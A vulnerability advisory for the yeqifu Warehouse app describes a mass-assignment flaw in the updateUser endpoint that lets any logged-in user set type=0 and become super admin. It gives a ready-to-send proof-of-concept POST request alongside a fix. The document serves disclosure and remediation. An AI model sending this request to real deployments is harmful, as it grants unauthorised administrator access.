# Warehouse — Mass Assignment Privilege Escalation (WH-VULN-002)

| Field | Value |
|-------|-------|
| Vendor | yeqifu |
| Product | Warehouse |
| Version | 0.0.1-SNAPSHOT |
| Type | Mass Assignment / Privilege Escalation |
| CWE | CWE-915, CWE-269 |
| Auth | Any logged-in user |

## Summary

`updateUser` binds `UserVo` (extends `User`) and writes it with `updateById()`. Client can set `type=0` and become super admin.

## Code

`UserController.updateUser` → `userService.updateById(userVo)`.  
`User.type`: `0` = super admin, `1` = normal.

## PoC

```http
POST /user/updateUser HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=SESSION_AFTER_LISI_LOGIN
Connection: close

id=4&type=0&available=1
```

Expected: `{"code":200,"msg":"修改成功"}`. User `lisi` (id=4) gets `type=0`.

## Impact

Self-promotion to super admin without role APIs.

## Fix

Whitelist fields for profile updates. Never take `type` / `pwd` / `salt` from the client. Require `user:update`.

## References

- `POC_VERIFICATION_REPORT.md` §2

## Evidence (auto-captured)

![WH-VULN-002-mass-assignment.png](./screenshots/WH-VULN-002-mass-assignment.png)

![WH-VULN-002-getNowUser.png](./screenshots/WH-VULN-002-getNowUser.png)
